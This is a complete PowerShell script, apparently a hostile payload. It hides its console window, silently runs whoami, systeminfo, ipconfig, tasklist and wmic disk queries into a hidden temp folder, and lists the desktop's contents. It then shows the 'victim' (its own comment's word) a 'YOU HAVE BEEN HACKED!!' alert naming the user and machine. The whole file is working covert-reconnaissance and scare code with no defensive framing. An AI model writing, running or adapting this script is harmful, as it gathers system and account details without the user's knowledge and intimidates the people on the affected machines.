#requires -version 5
$ErrorActionPreference = 'SilentlyContinue'
$ProgressPreference = 'SilentlyContinue'

# hide our own console even if -w h was stripped
try {
    $sig = '[DllImport("kernel32.dll")]public static extern IntPtr GetConsoleWindow();' +
           '[DllImport("user32.dll")]public static extern bool ShowWindow(IntPtr h,int c);'
    $w = Add-Type -MemberDefinition $sig -Name 'W' -Namespace 'H' -PassThru
    [void]$w::ShowWindow($w::GetConsoleWindow(), 0)
} catch { }

Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

$dir = Join-Path $env:TEMP ('.' + [guid]::NewGuid().ToString('N').Substring(0, 8))
New-Item -ItemType Directory -Path $dir -Force | Out-Null

$jobs = @(
    "whoami /all > `"$dir\u.txt`" 2>&1",
    "systeminfo > `"$dir\s.txt`" 2>&1",
    "ipconfig /all > `"$dir\i.txt`" 2>&1",
    "tasklist > `"$dir\t.txt`" 2>&1",
    "wmic logicaldisk get caption,size,freespace > `"$dir\d.txt`" 2>&1"
)
foreach ($c in $jobs) {
    Start-Process -FilePath $env:ComSpec -ArgumentList '/c', $c -WindowStyle Hidden -Wait
}

# --- collect anything useful, silently ---
try {
    $ss = New-Object -ComObject 'Shell.Application'
    $ss.Namespace(17).Items() | ForEach-Object { $_.Name } | Set-Content "$dir\desktop.txt"
} catch { }

[System.Media.SystemSounds]::Exclamation.Play()

# --- the only thing the victim sees ---
$f = New-Object System.Windows.Forms.Form
$f.Text            = 'Security Alert'
$f.ClientSize      = New-Object System.Drawing.Size(430, 180)
$f.StartPosition   = 'CenterScreen'
$f.TopMost         = $true
$f.FormBorderStyle = 'FixedDialog'
$f.MaximizeBox     = $false
$f.MinimizeBox     = $false
$f.BackColor       = [System.Drawing.Color]::FromArgb(14, 14, 14)

$t = New-Object System.Windows.Forms.Label
$t.Text      = "YOU HAVE BEEN HACKED!!"
$t.ForeColor = [System.Drawing.Color]::FromArgb(0, 255, 120)
$t.Font      = New-Object System.Drawing.Font('Consolas', 14, [System.Drawing.FontStyle]::Bold)
$t.SetBounds(20, 22, 390, 34)
$f.Controls.Add($t)

$m = New-Object System.Windows.Forms.Label
$m.Text      = "$env:USERNAME @ $env:COMPUTERNAME`r`n$env:USERDOMAIN"
$m.ForeColor = [System.Drawing.Color]::FromArgb(170, 170, 170)
$m.Font      = New-Object System.Drawing.Font('Consolas', 9)
$m.SetBounds(20, 62, 390, 50)
$f.Controls.Add($m)

$b = New-Object System.Windows.Forms.Button
$b.Text         = 'OK'
$b.SetBounds(175, 125, 80, 28)
$b.DialogResult = 'OK'
$f.Controls.Add($b)
$f.AcceptButton = $b

[void]$f.ShowDialog()
$f.Dispose()
